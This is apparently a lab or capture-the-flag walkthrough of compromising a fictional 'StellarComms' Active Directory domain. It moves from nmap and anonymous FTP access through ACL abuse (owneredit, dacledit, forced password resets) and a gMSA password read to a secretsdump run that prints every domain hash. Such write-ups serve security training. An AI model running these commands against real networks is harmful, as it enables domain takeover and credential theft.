---
title: StellarComms Walkthrough
description: "StellarComms lab walkthrough: FTP default credentials, Bloodhound ACL abuse (WriteOwner, WriteDACL), gMSA password read and secretsdump to reach Administrator."
date: 2026-12-18 00:00:00 +0000
categories: [Active Directory Hacking, Windows Hacking]
tags: [AD, Windows, Credential Harvesting, Password Spraying, Stellar Logs, ]
media_subpath: /assets/img/stellercomms-walkthrough/
render_with_liquid: false
---

## Machine Specific Summary

* [ ] Nmap the Target
* [ ] Enumeration
    * [ ] FTP
        * [ ] Dump all data into our Local Machine.
        * [ ] Here we found Default password for `junior.analyst`.
    * [ ] SMB
        * [ ] Found `junior.analyst` credential were correct.
            * [ ] Bloodhound data Exfilteration
            * [ ] Export all users from Domain.
            * [ ] Performed `AsRepRoastng` and `Kerberaosting` but failed.
    * [ ] HTTP
        * [ ] Web application running serves no purpose.
    * [ ] Bloodhound
        * [ ] `Junior.Analyst` had WriteOwner access over `StellarOps-Control` group.
            * [ ] Became owner of the Group.
            * [ ] Added `junior.analyst` to the group.
        * [ ] Found out that `StellarOps-Control` group members has `ForcedPasswordChange` access over `ops.controller`.
            * [ ] Changed the `ops.controller` passowrd.
* [ ] Initial Access
    * [ ] Got Winrm Access via `ops.controller` user.
* [ ] Privilege Escalation to Administrator
    * [ ] Found Password by using Stealer Logs technique using the tool. [Firepwd](https://github.com/lclevy/firepwd)
        * [ ] Credentials found = `astro.researcher`.
    * [ ] Found `astro.researcher` has `WriteDacl` privilege over `Eng.Payload` user.
        * [ ] We use Linux Impacket tool that Grant us Full Control, with the help of dacledit of impacket attackers can successfully modify the DACL.
        * [ ] After This forced Password change the `eng.payload` user because `targettedkerberoast` failed.
    * [ ] `eng.payload` has `ReadGMSAPassword` access over `SATLINK-SERVICE$` Computer/device.
        * [ ] using `nxc` ldap --gmsa flag we got `SATLINK-SERVICE$` NTLM hash.
    * [ ] `SATLINK-SERVICE$` has `GetChangesAll` access over DC.
        * [ ] Dump all credentials via `impacket-secretsdump`.
    * [ ] Shell as Administrator via evil-winrm.
        * [ ] Found Root.txt.

---

## We are given with.

![We are given with - StellarComms walkthrough, screenshot 1](image.png){: width="1070" height="260" }

---

# Machine Walkthrough
## Enumeration
### Nmap Output

```
# Nmap 7.99 scan initiated Thu Dec 17 03:26:40 2026 as: /usr/lib/nmap/nmap -vvv -p 21,53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,47001,49664,49665,49667,49672,49676,49679,49678,49684,49686,49690,49728,49738 -sV -v -A -Pn -oN nmap.txt 10.1.126.28
Nmap scan report for 10.1.126.28
Host is up, received user-set (0.23s latency).
Scanned at 2026-12-17 03:26:42 UTC for 116s

PORT      STATE SERVICE       REASON          VERSION
21/tcp    open  ftp           syn-ack ttl 126 Microsoft ftpd
| ftp-syst: 
|_  SYST: Windows_NT
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 09-12-25  11:29AM       <DIR>          Docs
| 09-10-25  11:15AM       <DIR>          IT
|_09-10-25  11:44AM       <DIR>          Pics
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-17 03:26:49Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: stellarcomms.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: stellarcomms.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC-STELLAR.stellarcomms.local
| Issuer: commonName=DC-STELLAR.stellarcomms.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-16T03:23:29
| Not valid after:  2027-06-17T03:23:29
| MD5:     89a0 00ae 7868 a594 da0f 2bd1 6c34 d6be
| SHA-1:   8297 0665 9d14 4b64 f992 0340 f123 eb2e 280e 8b6e
| SHA-256: b008 0ae7 155b 3911 2a34 943e 042f f2fa 1ba2 4ece 75b4 bfb7 0cac 8613 344f 4069
| -----BEGIN CERTIFICATE-----
| MIIC/jCCAeagAwIBAgIQd1zSjYVzFqdJI9S/BYiMfDANBgkqhkiG9w0BAQsFADAo
| MSYwJAYDVQQDEx1EQy1TVEVMTEFSLnN0ZWxsYXJjb21tcy5sb2NhbDAeFw0yNjEy
| MTYwMzIzMjlaFw0yNzA2MTcwMzIzMjlaMCgxJjAkBgNVBAMTHURDLVNURUxMQVIu
| c3RlbGxhcmNvbW1zLmxvY2FsMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKC
| AQEA3HuULYKwcOJfg06EjBhkXl6g234rHN6hE30WkQVr31Sjm47M8IOhpc3baS6L
| TXwdQsAfoslbIALc8pufJcxQuSIQf8Uqih/EzOD/kQrAZwr3xyjL6wqjVc8EZuDE
| sC3hAYfrFMinGmAy4zgKCH1V/EEilCx0hm3eHs8e0LxMhRnkNGWLkGVhaIPlRJsj
| qlO4KLcDA5yVC5WW0U/g5eeI2lEi9GqW4A3xhK6hTGQOFLiKf+EgCbQz+g4l7Xdj
| Ra1C8jbop1JmTdXLsxhHxWa0464gvdMnxR7D43M76d0NT9w7vavLvp21jlsBO6OY
| FHraNoG622RsZ9tFaCrcA5BKtQIDAQABoyQwIjATBgNVHSUEDDAKBggrBgEFBQcD
| ATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcNAQELBQADggEBAKCT4JoiBKNYFC1ALtXV
| Q4MkKYRDGO8yn5/LznsS8vBeJoQiivAC7CvQ2cNWVxk14B5IQa2gyM25uPLj4xiQ
| eHBmtbwXX/C39JUcfzKXTpCRCViDLb2pUDDQ6DT5Rd0hMFBzHjrNz10ymZIm1DrE
| tAmWGhFmPKkJsy0GE0BIciRoHYs29grg2WjSxTx0/f0uxeXt64iaR0jGlVNRo4aH
| mANruby8xX49GXhz2i9Vywt6hFcaiOxeCwc0tweT/8PP/pLEzEsS7pkzig0/5Wsb
| X45fRnUUzWVvJd1amIMkD3heSPB8BopHFdJ8PvL9Mn9iacj8V8drquihAf+yG2pc
| Bkg=
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: STELLARCOMMS
|   NetBIOS_Domain_Name: STELLARCOMMS
|   NetBIOS_Computer_Name: DC-STELLAR
|   DNS_Domain_Name: stellarcomms.local
|   DNS_Computer_Name: DC-STELLAR.stellarcomms.local
|   Product_Version: 10.0.17763
|_  System_Time: 2026-12-17T03:28:00+00:00
|_ssl-date: 2026-12-17T03:28:24+00:00; -1s from scanner time.
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
47001/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49665/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49672/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49676/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49678/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49679/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49684/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49686/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49690/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49728/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49738/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10|11|2022|2012|2016 (93%)
OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10 cpe:/o:microsoft:windows_11 cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows_server_2016
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Microsoft Windows Server 2019 (93%), Microsoft Windows 10 1709 - 22H2 (92%), Microsoft Windows 10 1909 (90%), Microsoft Windows 10 1909 - 2004 (90%), Microsoft Windows 11 24H2 - 25H2 (89%), Microsoft Windows Server 2022 (89%), Microsoft Windows Server 2012 R2 (88%), Microsoft Windows Server 2012 Data Center (88%), Microsoft Windows 10 20H2 (87%), Microsoft Windows Server 2016 (87%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=12/17%OT=21%CT=%CU=35554%PV=Y%DS=3%DC=T%G=N%TM=6B2356E6%P=x86_64-pc-linux-gnu)
SEQ(SP=102%GCD=1%ISR=105%TI=I%CI=I%TS=U)
SEQ(SP=FD%GCD=1%ISR=110%TI=I%CI=I%TS=U)
OPS(O1=M510NW8NNS%O2=M510NW8NNS%O3=M510NW8%O4=M510NW8NNS%O5=M510NW8NNS%O6=M510NNS)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FF70)
ECN(R=Y%DF=Y%T=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%T=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=Y%DF=Y%T=80%W=0%S=A%A=O%F=R%O=%RD=0%Q=)
T5(R=Y%DF=Y%T=80%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)
T6(R=Y%DF=Y%T=80%W=0%S=A%A=O%F=R%O=%RD=0%Q=)
U1(R=Y%DF=N%T=80%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)
IE(R=N)

Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=258 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC-STELLAR; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 10418/tcp): CLEAN (Couldn't connect)
|   Check 2 (port 9383/tcp): CLEAN (Couldn't connect)
|   Check 3 (port 12506/udp): CLEAN (Timeout)
|   Check 4 (port 63266/udp): CLEAN (Failed to receive data)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-17T03:28:02
|_  start_date: N/A

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   243.71 ms 10.200.0.1
2   ...
3   247.41 ms 10.1.126.28

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Dec 17 03:28:38 2026 -- 1 IP address (1 host up) scanned in 119.45 seconds
```

### FTP

Anonymous Login Successfull

![FTP - StellarComms walkthrough, screenshot 2](image-3.png){: width="867" height="414" }

Extracted all data

![FTP - StellarComms walkthrough, screenshot 3](image-4.png){: width="939" height="582" }

Found Default Password

![FTP - StellarComms walkthrough, screenshot 4](image-7.png){: width="1920" height="1003" }

Webshell Upload Failed

![FTP - StellarComms walkthrough, screenshot 5](image-2.png){: width="924" height="565" }

### HTTP

Nothing very serious

![HTTP - StellarComms walkthrough, screenshot 6](image-1.png){: width="1920" height="1002" }

### Setting hosts

![Setting hosts - StellarComms walkthrough, screenshot 7](image-5.png){: width="682" height="126" }

![Setting hosts - StellarComms walkthrough, screenshot 8](image-6.png){: width="940" height="138" }

### Found the working credentials.

![Found the working credentials - StellarComms walkthrough, screenshot 9](image-8.png){: width="951" height="115" }

#### Exporting all users

![Exporting all users - StellarComms walkthrough, screenshot 10](image-9.png){: width="961" height="567" }

#### Bloodhound Exfilteration Data

```bloodhound-python -u 'junior.analyst' -p 'Galaxy123!' -d 'stellarcomms.local' -ns 10.1.126.28 -c ALL --zip --dns-tcp```

![Bloodhound Exfilteration Data - StellarComms walkthrough, screenshot 11](image-11.png){: width="947" height="420" }

##### Juinor Analyst has writeOwner access over stealer-control

![Juinor Analyst has writeOwner access over stealer-control - StellarComms walkthrough, screenshot 12](image-10.png){: width="1628" height="872" }

```
impacket-owneredit -action write -new-owner 'junior.analyst' -target-dn 'CN=STELLAROPS-CONTROL,CN=USERS,DC=STELLARCOMMS,DC=LOCAL' 'stellarcomms.local'/'junior.analyst':'Galaxy123!' -dc-ip 10.1.126.28
```

![Juinor Analyst has writeOwner access over stealer-control - StellarComms walkthrough, screenshot 13](image-12.png){: width="950" height="214" }

```
impacket-dacledit -action 'write' -rights 'WriteMembers' -principal 'junior.analyst' -target-dn 'CN=STELLAROPS-CONTROL,CN=USERS,DC=STELLARCOMMS,DC=LOCAL' 'stellarcomms.local'/'junior.analyst':'Galaxy123!' -dc-ip 10.1.126.28
```

![Juinor Analyst has writeOwner access over stealer-control - StellarComms walkthrough, screenshot 14](image-13.png){: width="953" height="234" }

Adding ourself as a member of the group

`net rpc group addmem "STELLAROPS-CONTROL" junior.analyst -U stellarcomms.local/junior.analyst%'Galaxy123!' -S 10.1.126.28`

![Juinor Analyst has writeOwner access over stealer-control - StellarComms walkthrough, screenshot 15](image-14.png){: width="942" height="148" }

##### ForcedPasswordChange over ops.controller

![ForcedPasswordChange over ops.controller - StellarComms walkthrough, screenshot 16](image-15.png){: width="1615" height="750" }

Password Changed

`net rpc password "ops.controller" "newP@ssword2022" -U stellarcomms.local/junior.analyst%'Galaxy123!' -S 10.1.126.28`

![ForcedPasswordChange over ops.controller - StellarComms walkthrough, screenshot 17](image-16.png){: width="935" height="137" }

Got Winrm Access

![ForcedPasswordChange over ops.controller - StellarComms walkthrough, screenshot 18](image-17.png){: width="961" height="392" }

## Intial Access

![Intial Access - StellarComms walkthrough, screenshot 19](image-18.png){: width="942" height="301" }

![Intial Access - StellarComms walkthrough, screenshot 20](image-19.png){: width="928" height="645" }

### Evil-winrm Enumeration

Nothing

![Evil-winrm Enumeration - StellarComms walkthrough, screenshot 21](image-20.png){: width="709" height="222" }

Stealer Logs

![Evil-winrm Enumeration - StellarComms walkthrough, screenshot 22](image-21.png){: width="970" height="227" }

![Evil-winrm Enumeration - StellarComms walkthrough, screenshot 23](image-22.png){: width="941" height="493" }

### Found Password of astro

![Found Password of astro - StellarComms walkthrough, screenshot 24](image-23.png){: width="886" height="168" }

#### Bloodhound Enumeration

`astro.researcher` has WriteDACL access over `eng.payload`. 

![Bloodhound Enumeration - StellarComms walkthrough, screenshot 25](image-24.png){: width="1611" height="815" }

```
impacket-dacledit -action 'write' -rights 'FullControl' -principal 'astro.researcher' -target 'eng.payload' 'stellarcomms.local'/'astro.researcher':'Cosmos@42' -dc-ip 10.1.126.28
```

![Bloodhound Enumeration - StellarComms walkthrough, screenshot 26](image-25.png){: width="939" height="218" }

#### Targetted Kerberoasting

![Targetted Kerberoasting - StellarComms walkthrough, screenshot 27](image-26.png){: width="928" height="602" }

Failed.

![Targetted Kerberoasting - StellarComms walkthrough, screenshot 28](image-27.png){: width="870" height="172" }

#### Forced Password Change Succeded

![Forced Password Change Succeded - StellarComms walkthrough, screenshot 29](image-28.png){: width="932" height="143" }

### `eng.payload` has `ReadGMSAPassword` rights over `SATLINK-SERVICES` COmputer.

We will use `--gmsa` flag in nxc.

![eng.payload has ReadGMSAPassword rights over SATLINK-SERVICES COmputer - StellarComms walkthrough, screenshot 30](image-29.png){: width="936" height="196" }

`SATLINK-SERVICE$` auth successfull

![eng.payload has ReadGMSAPassword rights over SATLINK-SERVICES COmputer - StellarComms walkthrough, screenshot 31](image-30.png){: width="938" height="148" }

#### SATLINK-SERVICE$ privileges.

GetChangesInFilteredSet

![SATLINK-SERVICE$ privileges - StellarComms walkthrough, screenshot 32](image-31.png){: width="1575" height="602" }

`GetChangesAll` - Secret Dumping Privilege Access.

![SATLINK-SERVICE$ privileges - StellarComms walkthrough, screenshot 33](image-32.png){: width="1612" height="795" }

`GetChanges` - Secret Dumping Privilege Access.

![SATLINK-SERVICE$ privileges - StellarComms walkthrough, screenshot 34](image-33.png){: width="1637" height="828" }

```
impacket-secretsdump 'stellarcomms.local'/'SATLINK-SERVICE$'@10.1.126.28 -hashes ':79bf1bf9a74835490754ff7e4ea0c1d5'
```

```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:d3a97bfa75ebed92165ea2d67cd21002:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:a71b2f34ef6bf1c3a1d748eeea2616ec:::
stellarcomms.local\junior.analyst:1103:aad3b435b51404eeaad3b435b51404ee:5944e69e5f2c6dcffcb218e0b638aeaa:::
stellarcomms.local\ops.controller:1104:aad3b435b51404eeaad3b435b51404ee:fb54d1c05e301e024800c6ad99fe9b45:::
stellarcomms.local\astro.researcher:1105:aad3b435b51404eeaad3b435b51404ee:4ff610019b56e453b3c476cb34053a99:::
stellarcomms.local\eng.payload:1106:aad3b435b51404eeaad3b435b51404ee:fb54d1c05e301e024800c6ad99fe9b45:::
DC-STELLAR$:1000:aad3b435b51404eeaad3b435b51404ee:5966ab0f5938276db2279ea7db0fffdc:::
SATLINK-SERVICE$:1108:aad3b435b51404eeaad3b435b51404ee:79bf1bf9a74835490754ff7e4ea0c1d5:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:bfaf1e64a09cd38cf5f61c308386793e79b354fa338079da920e25e9245de6cb
Administrator:aes128-cts-hmac-sha1-96:03971364600219dc3305f9a37c7d7388
Administrator:des-cbc-md5:f7014cc7e9abbf2a
krbtgt:aes256-cts-hmac-sha1-96:f7bb4a22571764def7d09f40c3c0049cf345b30d1ee939c38caded287969cf96
krbtgt:aes128-cts-hmac-sha1-96:c39955ef6dbc9e5df8538eeef6c84670
krbtgt:des-cbc-md5:4c16bfb6a79bbff2
stellarcomms.local\junior.analyst:aes256-cts-hmac-sha1-96:44baf95a1b4b56eeab90b2f8e20f24e706f33beb0b9c6219fcd1ef63b69c15ca
stellarcomms.local\junior.analyst:aes128-cts-hmac-sha1-96:f68f7da5afc1611a334316010f4b2145
stellarcomms.local\junior.analyst:des-cbc-md5:3d67cd266e2a9e31
stellarcomms.local\ops.controller:aes256-cts-hmac-sha1-96:908c183cace3debf6a41fbb18511f166b32574de6d653125ed7729638f82fb21
stellarcomms.local\ops.controller:aes128-cts-hmac-sha1-96:e7b13f43d6982e4c641686855109005f
stellarcomms.local\ops.controller:des-cbc-md5:29bfc1d6d36d0d01
stellarcomms.local\astro.researcher:aes256-cts-hmac-sha1-96:cee970e6e9f45ffde1ee3a220d9ff7f00f6c9e8fddf2d81f9871ecbd02da3d64
stellarcomms.local\astro.researcher:aes128-cts-hmac-sha1-96:8b14ae2bddc8f12a4052376c0efc2e0b
stellarcomms.local\astro.researcher:des-cbc-md5:195b1c9b3437e3c8
stellarcomms.local\eng.payload:aes256-cts-hmac-sha1-96:d3d983dc4f765d3c9c73c5f2526c0c14b66e91a94c5d9a995628d625f066070f
stellarcomms.local\eng.payload:aes128-cts-hmac-sha1-96:b5eb8688790c100885f0a3a6f5a2d51f
stellarcomms.local\eng.payload:des-cbc-md5:6b97ab2a4f620275
DC-STELLAR$:aes256-cts-hmac-sha1-96:0e693238f19b0026cf64693798e75acab15a23d232b655ba042c58a4a3e617ad
DC-STELLAR$:aes128-cts-hmac-sha1-96:e4a9f431b28b98505a84d9add20dc235
DC-STELLAR$:des-cbc-md5:9e98a11c0e6e5ee5
SATLINK-SERVICE$:aes256-cts-hmac-sha1-96:fb28da853ce6fc10967158eaa1463c18ff50df52938409d38f6435479950ad31
SATLINK-SERVICE$:aes128-cts-hmac-sha1-96:4fe0a10b5cc0afee0aa3ce3bf41e8ea9
SATLINK-SERVICE$:des-cbc-md5:679149b3e9da672a
[*] Cleaning up...
```

![SATLINK-SERVICE$ privileges - StellarComms walkthrough, screenshot 35](image-34.png){: width="941" height="130" }

## Admin Access via Evil-winrm

![Admin Access via Evil-winrm - StellarComms walkthrough, screenshot 36](image-35.png){: width="940" height="137" }

![Admin Access via Evil-winrm - StellarComms walkthrough, screenshot 37](image-37.png){: width="934" height="301" }

![Admin Access via Evil-winrm - StellarComms walkthrough, screenshot 38](image-38.png){: width="911" height="797" }

## Nt Authority Access - Failed

![Nt Authority Access - Failed - StellarComms walkthrough, screenshot 39](image-36.png){: width="942" height="313" }

![Nt Authority Access - Failed - StellarComms walkthrough, screenshot 40](image-39.png){: width="920" height="268" }
